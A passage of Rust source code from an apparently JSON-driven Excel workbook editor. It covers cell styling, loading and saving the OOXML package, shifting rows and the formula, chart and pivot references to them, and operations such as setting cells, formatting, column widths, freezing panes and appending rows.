        let mut xf = self.get("cellXfs", s).or_else(|| self.get("cellXfs", 0)).unwrap_or_else(|| El::new("xf").a("numFmtId", "0").a("fontId", "0").a("fillId", "0").a("borderId", "0").a("xfId", "0"));
        if f.touches_font() {
            let fid: u32 = xf.attr("fontId").and_then(|x| x.parse().ok()).unwrap_or(0);
            let mut font = self.get("fonts", fid).unwrap_or_else(|| El::new("font").c(El::new("sz").a("val", "11")).c(El::new("name").a("val", "Calibri")));
            let onoff = |font: &mut El, n: &str, on: Option<bool>| match on {
                Some(true) => set_ordered(font, El::new(n), FONT_ORDER),
                Some(false) => font.remove_children(n),
                None => {}
            };
            onoff(&mut font, "b", f.bold);
            onoff(&mut font, "i", f.italic);
            onoff(&mut font, "strike", f.strike);
            match f.underline {
                Some(true) => set_ordered(&mut font, El::new("u"), FONT_ORDER),
                Some(false) => font.remove_children("u"),
                None => {}
            }
            if let Some(z) = f.size { set_ordered(&mut font, El::new("sz").a("val", &fmt_num(z)), FONT_ORDER); }
            if let Some(c) = &f.color { set_ordered(&mut font, El::new("color").a("rgb", &format!("FF{}", c)), FONT_ORDER); }
            if let Some(n) = &f.font {
                set_ordered(&mut font, El::new("name").a("val", n), FONT_ORDER);
                font.remove_children("scheme"); // a theme font would override the name
                font.remove_children("family");
            }
            let id = self.push("fonts", font);
            xf.set_attr("fontId", &id.to_string());
            xf.set_attr("applyFont", "1");
        }
        if let Some(c) = &f.fill {
            let fill = if c == "none" {
                El::new("fill").c(El::new("patternFill").a("patternType", "none"))
            } else {
                El::new("fill").c(El::new("patternFill").a("patternType", "solid").c(El::new("fgColor").a("rgb", &format!("FF{}", c))).c(El::new("bgColor").a("indexed", "64")))
            };
            let id = self.push("fills", fill);
            xf.set_attr("fillId", &id.to_string());
            xf.set_attr("applyFill", "1");
        }
        if let Some(b) = &f.border {
            let side = |n: &str| if b == "none" { El::new(n) } else { El::new(n).a("style", b).c(El::new("color").a("auto", "1")) };
            let border = El::new("border").c(side("left")).c(side("right")).c(side("top")).c(side("bottom")).c(El::new("diagonal"));
            let id = self.push("borders", border);
            xf.set_attr("borderId", &id.to_string());
            xf.set_attr("applyBorder", "1");
        }
        if let Some(code) = &f.number_format {
            let id = self.numfmt_id(code);
            xf.set_attr("numFmtId", &id.to_string());
            xf.set_attr("applyNumberFormat", "1");
        }
        if f.align.is_some() || f.valign.is_some() || f.wrap.is_some() {
            let mut al = xf.child("alignment").cloned().unwrap_or_else(|| El::new("alignment"));
            if let Some(a) = &f.align { al.set_attr("horizontal", a); }
            if let Some(a) = &f.valign { al.set_attr("vertical", a); }
            if let Some(w) = f.wrap {
                if w { al.set_attr("wrapText", "1"); } else { al.attrs.retain(|(k, _)| k != "wrapText"); }
            }
            xf.remove_children("alignment");
            xf.kids.insert(0, Node::El(al)); // alignment is xf's first child
            xf.set_attr("applyAlignment", "1");
        }
        let id = self.push("cellXfs", xf);
        self.cache.insert(key, id);
        id
    }
}

// ================================================================ the workbook

struct Sheet {
    name: String,
    path: String,
    doc: Option<Doc>,
    dirty: bool,
}

struct Book {
    pkg: Package,
    wb_path: String,
    wb: Doc,
    wb_rels: Doc,
    ct: Doc,
    styles: Option<(String, Styles)>,
    sheets: Vec<Sheet>,
    sst: Option<Vec<String>>,
    dirty_wb: bool,
    dirty_rels: bool,
    dirty_ct: bool,
    dirty_styles: bool,
    notes: Vec<String>,
}

impl Book {
    fn from_bytes(bytes: &[u8]) -> Result<Book, String> {
        let pkg = Package::from_bytes(bytes)?;
        let ct = pkg.xml("[Content_Types].xml")?.ok_or("Not an Excel workbook ([Content_Types].xml missing)")?;
        let wb_path = pkg
            .xml("_rels/.rels")?
            .and_then(|r| {
                r.root.children("Relationship").find(|x| x.attr("Type").map(|t| t.ends_with("/officeDocument")).unwrap_or(false))
                    .and_then(|x| x.attr("Target").map(|t| t.trim_start_matches('/').to_string()))
            })
            .unwrap_or_else(|| "xl/workbook.xml".into());
        let wb = pkg.xml(&wb_path)?.ok_or("Not an Excel workbook (workbook.xml missing)")?;
        if wb.root.name != "workbook" {
            return Err("Not a standard Excel workbook (strict OOXML or a prefixed workbook is not supported)".into());
        }
        let rels_path = rels_path_of(&wb_path);
        let wb_rels = pkg.xml(&rels_path)?.ok_or("Broken workbook: relationships missing")?;
        let dir = dir_of(&wb_path);
        let mut sheets = Vec::new();
        if let Some(ss) = wb.root.child("sheets") {
            for s in ss.children("sheet") {
                let rid = s.attr("r:id").unwrap_or("");
                let rel = wb_rels.root.children("Relationship").find(|r| r.attr("Id") == Some(rid));
                let Some(rel) = rel else { continue };
                if !rel.attr("Type").unwrap_or("").ends_with("/worksheet") {
                    continue; // chart sheets / dialog sheets are not editable here
                }
                sheets.push(Sheet {
                    name: s.attr("name").unwrap_or("").to_string(),
                    path: resolve_target(&dir, rel.attr("Target").unwrap_or("")),
                    doc: None,
                    dirty: false,
                });
            }
        }
        if sheets.is_empty() {
            return Err("The workbook has no worksheets".into());
        }
        let styles = match wb_rels.root.children("Relationship").find(|r| r.attr("Type").map(|t| t.ends_with("/styles")).unwrap_or(false)) {
            Some(r) => {
                let p = resolve_target(&dir, r.attr("Target").unwrap_or(""));
                pkg.xml(&p)?.map(|d| (p, Styles { doc: d, cache: HashMap::new() }))
            }
            None => None,
        };
        Ok(Book { pkg, wb_path, wb, wb_rels, ct, styles, sheets, sst: None, dirty_wb: false, dirty_rels: false, dirty_ct: false, dirty_styles: false, notes: Vec::new() })
    }

    fn sheet_index(&self, name: Option<&str>) -> Result<usize, String> {
        match name.map(|n| n.trim()).filter(|n| !n.is_empty()) {
            None => Ok(0),
            Some(n) => self.sheets.iter().position(|s| s.name.eq_ignore_ascii_case(n)).ok_or_else(|| {
                format!("no sheet named '{}' (sheets: {})", n, self.sheets.iter().map(|s| s.name.as_str()).collect::<Vec<_>>().join(", "))
            }),
        }
    }

    fn load(&mut self, i: usize) -> Result<(), String> {
        if self.sheets[i].doc.is_none() {
            let mut d = self.pkg.xml(&self.sheets[i].path)?.ok_or_else(|| format!("sheet part {} missing", self.sheets[i].path))?;
            normalise_refs(&mut d.root);
            self.sheets[i].doc = Some(d);
        }
        Ok(())
    }

    fn ws(&mut self, i: usize) -> Result<&mut El, String> {
        self.load(i)?;
        self.sheets[i].dirty = true;
        Ok(&mut self.sheets[i].doc.as_mut().unwrap().root)
    }

    fn styles(&mut self) -> &mut Styles {
        if self.styles.is_none() {
            let dir = dir_of(&self.wb_path);
            let path = format!("{}styles.xml", dir);
            let doc = xmldom::parse(STYLES_MIN).unwrap();
            self.add_rel("styles", "styles.xml");
            self.ensure_override(&path, "application/vnd.openxmlformats-officedocument.spreadsheetml.styles+xml");
            self.styles = Some((path, Styles { doc, cache: HashMap::new() }));
        }
        self.dirty_styles = true;
        &mut self.styles.as_mut().unwrap().1
    }

    fn add_rel(&mut self, kind: &str, target: &str) -> String {
        let n = self.wb_rels.root.children("Relationship").filter_map(|r| r.attr("Id")?.strip_prefix("rId")?.parse::<u32>().ok()).max().unwrap_or(0) + 1;
        let id = format!("rId{}", n);
        self.wb_rels.root.kids.push(Node::El(El::new("Relationship").a("Id", &id).a("Type", &format!("{}{}", RT, kind)).a("Target", target)));
        self.dirty_rels = true;
        id
    }

    fn ensure_override(&mut self, part: &str, ct: &str) {
        let pn = format!("/{}", part);
        if !self.ct.root.children("Override").any(|o| o.attr("PartName").map(|p| p.eq_ignore_ascii_case(&pn)).unwrap_or(false)) {
            self.ct.root.kids.push(Node::El(El::new("Override").a("PartName", &pn).a("ContentType", ct)));
            self.dirty_ct = true;
        }
    }

    fn shared_strings(&mut self) -> &Vec<String> {
        if self.sst.is_none() {
            let dir = dir_of(&self.wb_path);
            let mut v = Vec::new();
            if let Some(r) = self.wb_rels.root.children("Relationship").find(|r| r.attr("Type").map(|t| t.ends_with("/sharedStrings")).unwrap_or(false)) {
                let p = resolve_target(&dir, r.attr("Target").unwrap_or(""));
                if let Ok(Some(d)) = self.pkg.xml(&p) {
                    for si in d.root.children("si") {
                        let mut ts = Vec::new();
                        si.find_all("t", &mut ts);
                        let direct = si.child("t").map(|t| el_text(t));
                        v.push(direct.unwrap_or_else(|| ts.iter().map(|t| el_text(t)).collect()));
                    }
                }
            }
            self.sst = Some(v);
        }
        self.sst.as_ref().unwrap()
    }

    /// Parts linked from a sheet (its rels), by relationship type suffix.
    fn sheet_links(&self, i: usize, kind: &str) -> Vec<String> {
        let path = &self.sheets[i].path;
        let dir = dir_of(path);
        match self.pkg.xml(&rels_path_of(path)) {
            Ok(Some(r)) => r.root.children("Relationship")
                .filter(|x| x.attr("Type").map(|t| t.ends_with(&format!("/{}", kind))).unwrap_or(false))
                .map(|x| resolve_target(&dir, x.attr("Target").unwrap_or("")))
                .collect(),
            _ => Vec::new(),
        }
    }

    fn to_bytes(mut self) -> Result<Vec<u8>, String> {
        // formulas recalculate when Excel opens the file; the old calculation chain must go
        let calc_rels: Vec<(String, String)> = self.wb_rels.root.children("Relationship")
            .filter(|r| r.attr("Type").map(|t| t.ends_with("/calcChain")).unwrap_or(false))
            .map(|r| (r.attr("Id").unwrap_or("").to_string(), resolve_target(&dir_of(&self.wb_path), r.attr("Target").unwrap_or(""))))
            .collect();
        for (id, path) in calc_rels {
            self.pkg.remove(&path);
            self.wb_rels.root.kids.retain(|n| !matches!(n, Node::El(e) if e.attr("Id") == Some(id.as_str())));
            let pn = format!("/{}", path);
            self.ct.root.kids.retain(|n| !matches!(n, Node::El(e) if e.attr("PartName").map(|p| p.eq_ignore_ascii_case(&pn)).unwrap_or(false)));
            self.dirty_rels = true;
            self.dirty_ct = true;
        }
        let calc = ensure_child(&mut self.wb.root, "calcPr", WB_ORDER);
        calc.set_attr("fullCalcOnLoad", "1");
        if calc.attr("calcId").is_none() {
            calc.set_attr("calcId", "191029");
        }
        self.dirty_wb = true;

        for s in self.sheets.iter_mut() {
            if s.dirty {
                if let Some(d) = s.doc.as_mut() {
                    update_dimension(&mut d.root);
                    self.pkg.set(&s.path, xmldom::to_string(d).into_bytes());
                }
            }
        }
        let wb_path = self.wb_path.clone();
        if self.dirty_wb {
            self.pkg.set(&wb_path, xmldom::to_string(&self.wb).into_bytes());
        }
        if self.dirty_rels {
            self.pkg.set(&rels_path_of(&wb_path), xmldom::to_string(&self.wb_rels).into_bytes());
        }
        if self.dirty_ct {
            self.pkg.set("[Content_Types].xml", xmldom::to_string(&self.ct).into_bytes());
        }
        if self.dirty_styles {
            if let Some((p, st)) = &self.styles {
                self.pkg.set(&p.clone(), xmldom::to_string(&st.doc).into_bytes());
            }
        }
        self.pkg.to_bytes()
    }
}

fn el_text(e: &El) -> String {
    e.kids.iter().filter_map(|n| if let Node::Text(t) = n { Some(t.as_str()) } else { None }).collect()
}

/// Rows and cells may omit r="..." in the file; we give every one an explicit address.
fn normalise_refs(ws: &mut El) {
    let Some(sd) = ws.child_mut("sheetData") else { return };
    let mut next_row = 1u32;
    for row in sd.elems_mut().filter(|e| e.name == "row") {
        let r = row.attr("r").and_then(|x| x.parse::<u32>().ok()).unwrap_or(next_row);
        row.set_attr("r", &r.to_string());
        next_row = r + 1;
        let mut next_col = 1u32;
        for c in row.elems_mut().filter(|e| e.name == "c") {
            let col = c.attr("r").and_then(parse_cell).map(|(c, _)| c).unwrap_or(next_col);
            c.set_attr("r", &cell_name(col, r));
            next_col = col + 1;
        }
    }
}

fn sheet_data(ws: &mut El) -> &mut El {
    ensure_child(ws, "sheetData", WS_ORDER)
}

fn row_num(e: &El) -> u32 {
    e.attr("r").and_then(|x| x.parse().ok()).unwrap_or(0)
}

/// The <c> element for (col,row), created in the right place if missing.
fn cell_mut(ws: &mut El, col: u32, row: u32) -> &mut El {
    let sd = sheet_data(ws);
    let pos = sd.kids.iter().position(|n| matches!(n, Node::El(e) if e.name == "row" && row_num(e) >= row));
    let ri = match pos {
        Some(p) if matches!(&sd.kids[p], Node::El(e) if row_num(e) == row) => p,
        Some(p) => {
            sd.kids.insert(p, Node::El(El::new("row").a("r", &row.to_string())));
            p
        }
        None => {
            sd.kids.push(Node::El(El::new("row").a("r", &row.to_string())));
            sd.kids.len() - 1
        }
    };
    let Node::El(r) = &mut sd.kids[ri] else { unreachable!() };
    let ccol = |e: &El| e.attr("r").and_then(parse_cell).map(|x| x.0).unwrap_or(0);
    let pos = r.kids.iter().position(|n| matches!(n, Node::El(e) if e.name == "c" && ccol(e) >= col));
    let ci = match pos {
        Some(p) if matches!(&r.kids[p], Node::El(e) if ccol(e) == col) => p,
        Some(p) => {
            r.kids.insert(p, Node::El(El::new("c").a("r", &cell_name(col, row))));
            p
        }
        None => {
            // cells go before a row's extLst, if any
            let p = r.kids.iter().position(|n| matches!(n, Node::El(e) if e.name == "extLst")).unwrap_or(r.kids.len());
            r.kids.insert(p, Node::El(El::new("c").a("r", &cell_name(col, row))));
            p
        }
    };
    let Node::El(c) = &mut r.kids[ci] else { unreachable!() };
    c
}

fn used_bounds(ws: &El) -> Option<(u32, u32, u32, u32)> {
    let sd = ws.child("sheetData")?;
    let (mut c1, mut r1, mut c2, mut r2) = (u32::MAX, u32::MAX, 0, 0);
    for row in sd.children("row") {
        for c in row.children("c") {
            if let Some((col, r)) = c.attr("r").and_then(parse_cell) {
                c1 = c1.min(col);
                c2 = c2.max(col);
                r1 = r1.min(r);
                r2 = r2.max(r);
            }
        }
    }
    (c2 > 0).then_some((c1, r1, c2, r2))
}

fn last_row(ws: &El) -> u32 {
    ws.child("sheetData").map(|sd| sd.children("row").filter(|r| r.has("c")).map(row_num).max().unwrap_or(0)).unwrap_or(0)
}

fn update_dimension(ws: &mut El) {
    let r = used_bounds(ws).map(|(a, b, c, d)| range_name(a, b, c, d)).unwrap_or_else(|| "A1".into());
    if let Some(d) = ws.child_mut("dimension") {
        d.set_attr("ref", &r);
    } else {
        insert_ordered(ws, El::new("dimension").a("ref", &r), WS_ORDER);
    }
}

fn cell_display(c: &El, sst: &[String]) -> String {
    let v = c.child("v").map(el_text).unwrap_or_default();
    match c.attr("t") {
        Some("s") => v.parse::<usize>().ok().and_then(|i| sst.get(i).cloned()).unwrap_or_default(),
        Some("inlineStr") => {
            let mut ts = Vec::new();
            if let Some(is) = c.child("is") {
                is.find_all("t", &mut ts);
            }
            ts.iter().map(|t| el_text(t)).collect()
        }
        _ => v,
    }
}

// ================================================================ operations

fn arg_sheet(op: &Value) -> Option<&str> {
    op.get("sheet").and_then(|v| v.as_str())
}

fn need_range(op: &Value, key: &str) -> Result<(u32, u32, u32, u32), String> {
    let r = op.get(key).and_then(|v| v.as_str()).ok_or_else(|| format!("'{}' (like \"A1:C5\") is required", key))?;
    let rg = parse_range(r).ok_or_else(|| format!("'{}' is not a cell or range like A1 or A1:C5", r))?;
    let cells = (rg.2 - rg.0 + 1) as usize * (rg.3 - rg.1 + 1) as usize;
    if cells > MAX_CELLS_PER_OP {
        return Err(format!("range {} has {} cells (max {} per operation)", r, cells, MAX_CELLS_PER_OP));
    }
    Ok(rg)
}

/// Write one value; dates also get a date format if the cell has none.
fn write_cell(b: &mut Book, si: usize, col: u32, row: u32, v: &CellVal) -> Result<(), String> {
    let style_now: u32 = {
        let ws = b.ws(si)?;
        cell_mut(ws, col, row).attr("s").and_then(|x| x.parse().ok()).unwrap_or(0)
    };
    let new_style = if let CellVal::Date(serial) = v {
        let has_date = b.styles.as_ref().map(|(_, s)| s.xf_date_formatted(style_now)).unwrap_or(false);
        if has_date {
            None
        } else {
            let code = if serial.fract() == 0.0 { "yyyy-mm-dd" } else { "yyyy-mm-dd hh:mm" };
            Some(b.styles().derive(style_now, &Fmt { number_format: Some(code.into()), ..Default::default() }))
        }
    } else {
        None
    };
    let ws = b.ws(si)?;
    let c = cell_mut(ws, col, row);
    put_value(c, v);
    if let Some(s) = new_style {
        c.set_attr("s", &s.to_string());
    }
    if matches!(v, CellVal::Clear) && c.attr("s").is_none() {
        // an empty, unstyled cell: drop it
        let ws = b.ws(si)?;
        let sd = sheet_data(ws);
        for row_el in sd.elems_mut().filter(|e| e.name == "row" && row_num(e) == row) {
            row_el.kids.retain(|n| !matches!(n, Node::El(e) if e.name == "c" && e.attr("r").and_then(parse_cell) == Some((col, row))));
        }
    }
    Ok(())
}

fn rows_from(v: &Value, what: &str) -> Result<Vec<Vec<CellVal>>, String> {
    let rows = v.as_array().ok_or_else(|| format!("'{}' must be a list of rows (each a list of cells)", what))?;
    let mut out = Vec::new();
    for (i, r) in rows.iter().enumerate() {
        let cells = r.as_array().ok_or_else(|| format!("row {} of '{}' must be a list", i + 1, what))?;
        if cells.len() > 1000 {
            return Err("too many columns in one row (max 1000)".into());
        }
        out.push(cells.iter().map(cell_val).collect::<Result<Vec<_>, _>>().map_err(|e| format!("row {}: {}", i + 1, e))?);
    }
    if out.len() > 10_000 {
        return Err("too many rows in one operation (max 10,000)".into());
    }
    Ok(out)
}

fn has_structure_that_blocks_row_moves(b: &Book, si: usize) -> Option<String> {
    let ws = b.sheets[si].doc.as_ref().map(|d| &d.root)?;
    if ws.has("tableParts") {
        return Some("this sheet has an Excel Table".into());
    }
    if ws.has("drawing") {
        return Some("this sheet has a chart, picture or shape".into());
    }
    None
}

/// Shift rows on sheet `si` and every reference to it across the workbook.
fn move_rows(b: &mut Book, si: usize, s: Shift) -> Result<(), String> {
    let target = b.sheets[si].name.clone();
    // 1. the rows themselves
    {
        let ws = b.ws(si)?;
        let sd = sheet_data(ws);
        let rows = std::mem::take(&mut sd.kids);
        for n in rows {
            match n {
                Node::El(mut row) if row.name == "row" => {
                    let r = row_num(&row);
                    let Some(nr) = s.row(r) else { continue };
                    row.set_attr("r", &nr.to_string());
                    for c in row.elems_mut().filter(|e| e.name == "c") {
                        if let Some((col, _)) = c.attr("r").and_then(parse_cell) {
                            c.set_attr("r", &cell_name(col, nr));
                        }
                    }
                    sd.kids.push(Node::El(row));
                }
                other => sd.kids.push(other),
            }
        }
        // 2. merges, conditional formats, validations, hyperlinks, filter
        let mut no_merges_left = false;
        if let Some(m) = ws.child_mut("mergeCells") {
            m.kids.retain_mut(|n| match n {
                Node::El(e) => {
                    let nr = shift_sqref(e.attr("ref").unwrap_or(""), s);
                    if nr.is_empty() || !nr.contains(':') {
                        false
                    } else {
                        e.set_attr("ref", &nr);
                        true
                    }
                }
                _ => true,
            });
            let n = m.elems().count();
            m.set_attr("count", &n.to_string());
            no_merges_left = n == 0;
        }
        if no_merges_left {
            ws.remove_children("mergeCells");
        }
        ws.kids.retain_mut(|n| match n {
            Node::El(cf) if cf.name == "conditionalFormatting" => {
                let nr = shift_sqref(cf.attr("sqref").unwrap_or(""), s);
                cf.set_attr("sqref", &nr);
                let mut fs = Vec::new();
                collect_formula_els(cf, &mut fs);
                for f in fs {
                    let t = el_text(f);
                    set_text(f, &shift_formula(&t, &target, true, s));
                }
                !nr.is_empty()
            }
            _ => true,
        });
        if let Some(dv) = ws.child_mut("dataValidations") {
            dv.kids.retain_mut(|n| match n {
                Node::El(e) => {
                    let nr = shift_sqref(e.attr("sqref").unwrap_or(""), s);
                    e.set_attr("sqref", &nr);
                    for f in e.elems_mut().filter(|x| x.name == "formula1" || x.name == "formula2") {
                        let t = el_text(f);
                        set_text(f, &shift_formula(&t, &target, true, s));
                    }
                    !nr.is_empty()
                }
                _ => true,
            });
        }
        if let Some(h) = ws.child_mut("hyperlinks") {
            h.kids.retain_mut(|n| match n {
                Node::El(e) => {
                    let nr = shift_sqref(e.attr("ref").unwrap_or(""), s);
                    e.set_attr("ref", &nr);
                    !nr.is_empty()
                }
                _ => true,
            });
        }
        if let Some(af) = ws.child_mut("autoFilter") {
            let nr = shift_sqref(af.attr("ref").unwrap_or(""), s);
            if !nr.is_empty() {
                af.set_attr("ref", &nr);
            }
        }
    }
    // 3. formulas on every sheet
    for i in 0..b.sheets.len() {
        b.load(i)?;
        let home = i == si;
        let mut changed = false;
        if let Some(sd) = b.sheets[i].doc.as_mut().and_then(|d| d.root.child_mut("sheetData")) {
            for row in sd.elems_mut().filter(|e| e.name == "row") {
                for c in row.elems_mut().filter(|e| e.name == "c") {
                    if let Some(f) = c.child_mut("f") {
                        let t = el_text(f);
                        let nt = shift_formula(&t, &target, home, s);
                        if nt != t {
                            set_text(f, &nt);
                            changed = true;
                        }
                        if home {
                            if let Some(r) = f.attr("ref").map(|x| x.to_string()) {
                                let nr = shift_sqref(&r, s);
                                if !nr.is_empty() {
                                    f.set_attr("ref", &nr);
                                    changed = true;
                                }
                            }
                        }
                    }
                }
            }
        }
        if changed || home {
            b.sheets[i].dirty = true;
        }
    }
    // 4. defined names, charts and pivot sources that point at this sheet
    if let Some(dn) = b.wb.root.child_mut("definedNames") {
        for d in dn.elems_mut() {
            let t = el_text(d);
            let nt = shift_formula(&t, &target, false, s);
            if nt != t {
                set_text(d, &nt);
                b.dirty_wb = true;
            }
        }
    }
    rewrite_charts_and_pivots(b, |f| shift_formula(f, &target, false, s), |sheet, r| {
        if sheet.eq_ignore_ascii_case(&target) { Some(shift_sqref(r, s)) } else { None }
    })?;
    Ok(())
}

fn collect_formula_els<'a>(e: &'a mut El, out: &mut Vec<&'a mut El>) {
    for c in e.elems_mut() {
        if c.name == "formula" {
            out.push(c);
        } else {
            collect_formula_els(c, out);
        }
    }
}

fn set_text(e: &mut El, t: &str) {
    e.kids.retain(|n| !matches!(n, Node::Text(_)));
    e.kids.insert(0, Node::Text(t.to_string()));
}

/// Chart series formulas (c:f) and pivot cache sources across the package.
fn rewrite_charts_and_pivots(
    b: &mut Book,
    f_map: impl Fn(&str) -> String,
    pivot_map: impl Fn(&str, &str) -> Option<String>,
) -> Result<(), String> {
    for name in b.pkg.names() {
        let lower = name.to_lowercase();
        let is_chart = lower.contains("/charts/chart") && lower.ends_with(".xml");
        let is_pivot = lower.contains("/pivotcache/pivotcachedefinition") && lower.ends_with(".xml");
        if !is_chart && !is_pivot {
            continue;
        }
        let Some(mut d) = b.pkg.xml(&name)? else { continue };
        let mut changed = false;
        if is_chart {
            fn walk(e: &mut El, f_map: &dyn Fn(&str) -> String, changed: &mut bool) {
                for c in e.elems_mut() {
                    if c.name == "c:f" {
                        let t = el_text(c);
                        let nt = f_map(&t);
                        if nt != t {
                            set_text(c, &nt);
                            *changed = true;
                        }
                    } else {
                        walk(c, f_map, changed);
                    }
                }
            }
            walk(&mut d.root, &f_map, &mut changed);
        } else if let Some(src) = d.root.child_mut("cacheSource").and_then(|c| c.child_mut("worksheetSource")) {
            if let (Some(sh), Some(r)) = (src.attr("sheet").map(|x| x.to_string()), src.attr("ref").map(|x| x.to_string())) {
                if let Some(nr) = pivot_map(&sh, &r) {
                    if !nr.is_empty() && nr != r {
                        src.set_attr("ref", &nr);
                        changed = true;
                    }
                }
            }
        }
        if changed {
            b.pkg.set(&name, xmldom::to_string(&d).into_bytes());
        }
    }
    Ok(())
}

fn valid_sheet_name(name: &str, b: &Book, except: Option<usize>) -> Result<String, String> {
    let n = name.trim();
    if n.is_empty() || n.chars().count() > 31 {
        return Err("sheet names must be 1-31 characters".into());
    }
    if n.contains(['[', ']', ':', '*', '?', '/', '\\']) || n.starts_with('\'') || n.ends_with('\'') {
        return Err("sheet names can't contain [ ] : * ? / \\ or start/end with '".into());
    }
    if n.eq_ignore_ascii_case("history") {
        return Err("'History' is reserved by Excel".into());
    }
    if b.sheets.iter().enumerate().any(|(i, s)| Some(i) != except && s.name.eq_ignore_ascii_case(n)) {
        return Err(format!("a sheet named '{}' already exists", n));
    }
    Ok(n.to_string())
}

fn apply_op(b: &mut Book, op: &Value) -> Result<String, String> {
    let name = op.get("op").and_then(|v| v.as_str()).ok_or("each operation needs \"op\"")?;
    match name {
        "set_cells" => {
            let si = b.sheet_index(arg_sheet(op))?;
            let mut n = 0usize;
            let mut formulas = 0;
            if let Some(map) = op.get("cells").and_then(|v| v.as_object()) {
                if map.len() > MAX_CELLS_PER_OP {
                    return Err("too many cells in one operation".into());
                }
                for (addr, v) in map {
                    let (col, row) = parse_cell(addr).ok_or_else(|| format!("'{}' is not a cell address like B3", addr))?;
                    let cv = cell_val(v).map_err(|e| format!("{}: {}", addr, e))?;
                    if matches!(cv, CellVal::Formula(_)) { formulas += 1; }
                    write_cell(b, si, col, row, &cv)?;
                    n += 1;
                }
            }
            if let Some(vals) = op.get("values") {
                let (c0, r0) = op.get("start").and_then(|v| v.as_str()).and_then(parse_cell).ok_or("with 'values' give 'start' (top-left cell like A2)")?;
                for (i, row) in rows_from(vals, "values")?.iter().enumerate() {
                    for (j, cv) in row.iter().enumerate() {
                        if matches!(cv, CellVal::Formula(_)) { formulas += 1; }
                        write_cell(b, si, c0 + j as u32, r0 + i as u32, cv)?;
                        n += 1;
                    }
                }
            }
            if n == 0 {
                return Err("give 'cells' ({\"B3\": 120, ...}) or 'start' + 'values' (rows)".into());
            }
            let sheet = b.sheets[si].name.clone();
            Ok(format!("{}: set {} cell(s){}", sheet, n, if formulas > 0 { format!(" ({} formula(s))", formulas) } else { String::new() }))
        }
        "format" => {
            let si = b.sheet_index(arg_sheet(op))?;
            let (c1, r1, c2, r2) = need_range(op, "range")?;
            let f = Fmt::from_json(op)?;
            if f.is_empty() {
                return Err("nothing to change: give bold/italic/underline/strike/color/fill/size/font/number_format/align/valign/wrap/border".into());
            }
            for row in r1..=r2 {
                for col in c1..=c2 {
                    let cur: u32 = { let ws = b.ws(si)?; cell_mut(ws, col, row).attr("s").and_then(|x| x.parse().ok()).unwrap_or(0) };
                    let ns = b.styles().derive(cur, &f);
                    let ws = b.ws(si)?;
                    cell_mut(ws, col, row).set_attr("s", &ns.to_string());
                }
            }
            Ok(format!("{}!{}: {}", b.sheets[si].name, range_name(c1, r1, c2, r2), f.describe()))
        }
        "column_width" => {
            let si = b.sheet_index(arg_sheet(op))?;
            let spec = op.get("columns").and_then(|v| v.as_str()).ok_or("'columns' like \"A\" or \"A:D\" is required")?;
            let (a, z) = match spec.split_once(':') {
                Some((x, y)) => (col_to_num(x.trim()), col_to_num(y.trim())),
                None => (col_to_num(spec.trim()), col_to_num(spec.trim())),
            };
            let (a, z) = match (a, z) { (Some(a), Some(z)) => (a.min(z), a.max(z)), _ => return Err(format!("'{}' is not a column like A or A:D", spec)) };
            let auto = op.get("width").map(|w| w.as_str() == Some("auto")).unwrap_or(true);
            let mut widths = Vec::new();
            for col in a..=z {
                let w = if auto {
                    let sst = b.shared_strings().clone();
                    let ws = b.ws(si)?;
                    let longest = ws.child("sheetData").map(|sd| sd.children("row").filter_map(|r| r.children("c").find(|c| c.attr("r").and_then(parse_cell).map(|x| x.0) == Some(col))).map(|c| cell_display(c, &sst).lines().map(|l| l.chars().count()).max().unwrap_or(0)).max().unwrap_or(0)).unwrap_or(0);
                    ((longest as f64) * 1.15 + 2.0).clamp(8.0, 60.0)
                } else {
                    op.get("width").and_then(|v| v.as_f64()).filter(|w| (0.5..=255.0).contains(w)).ok_or("'width' must be a number of characters (0.5-255) or \"auto\"")?
                };
                widths.push((col, (w * 100.0).round() / 100.0));
            }
            let ws = b.ws(si)?;
            set_col_widths(ws, &widths);
            Ok(format!("{}: column {} width {}", b.sheets[si].name, if a == z { num_to_col(a) } else { format!("{}:{}", num_to_col(a), num_to_col(z)) }, if auto { "auto".to_string() } else { widths[0].1.to_string() }))
        }
        "freeze" => {
            let si = b.sheet_index(arg_sheet(op))?;
            let rows = op.get("rows").and_then(|v| v.as_u64()).unwrap_or(1).min(1000) as u32;
            let cols = op.get("cols").and_then(|v| v.as_u64()).unwrap_or(0).min(100) as u32;
            let ws = b.ws(si)?;
            let views = ensure_child(ws, "sheetViews", WS_ORDER);
            if !views.has("sheetView") {
                views.kids.push(Node::El(El::new("sheetView").a("workbookViewId", "0")));
            }
            let view = views.child_mut("sheetView").unwrap();
            view.remove_children("pane");
            view.remove_children("selection");
            if rows > 0 || cols > 0 {
                let active = match (rows > 0, cols > 0) { (true, true) => "bottomRight", (true, false) => "bottomLeft", _ => "topRight" };
                let tl = cell_name(cols + 1, rows + 1);
                let mut pane = El::new("pane");
                if cols > 0 { pane.set_attr("xSplit", &cols.to_string()); }
                if rows > 0 { pane.set_attr("ySplit", &rows.to_string()); }
                pane = pane.a("topLeftCell", &tl).a("activePane", active).a("state", "frozen");
                view.kids.insert(0, Node::El(El::new("selection").a("pane", active).a("activeCell", &tl).a("sqref", &tl)));
                view.kids.insert(0, Node::El(pane));
                Ok(format!("{}: froze {} row(s), {} column(s)", b.sheets[si].name, rows, cols))
            } else {
                Ok(format!("{}: unfroze panes", b.sheets[si].name))
            }
        }
        "append_rows" => {
            let si = b.sheet_index(arg_sheet(op))?;
            let rows = rows_from(op.get("rows").unwrap_or(&Value::Null), "rows")?;
            if rows.is_empty() {
                return Err("'rows' is empty".into());
            }
            b.load(si)?;
            let old_last = last_row(&b.sheets[si].doc.as_ref().unwrap().root);
                        // each new cell copies the style used MOST in its column among cells holding a value
            // (not just the row above: that may be a half-empty notes row, or a one-off date)
            let above: HashMap<u32, String> = {
                let ws = &b.sheets[si].doc.as_ref().unwrap().root;
                let mut counts: HashMap<u32, HashMap<String, (u32, u32)>> = HashMap::new(); // col -> style -> (count, last row)
                if let Some(sd) = ws.child("sheetData") {
                    for r in sd.children("row") {
                        for c in r.children("c") {
                            let (Some((col, row)), Some(st)) = (c.attr("r").and_then(parse_cell), c.attr("s")) else { continue };
                            if c.has("v") || c.has("f") || c.has("is") {
                                let e = counts.entry(col).or_default().entry(st.to_string()).or_insert((0, 0));
                                e.0 += 1;
                                e.1 = row;
                            }
                        }
                    }
                }
                counts
                    .into_iter()
                    .filter_map(|(col, m)| m.into_iter().max_by_key(|(_, (n, last))| (*n, *last)).map(|(st, _)| (col, st)))
                    .collect()
            };
            let first_new = old_last + 1;
            for (i, row) in rows.iter().enumerate() {
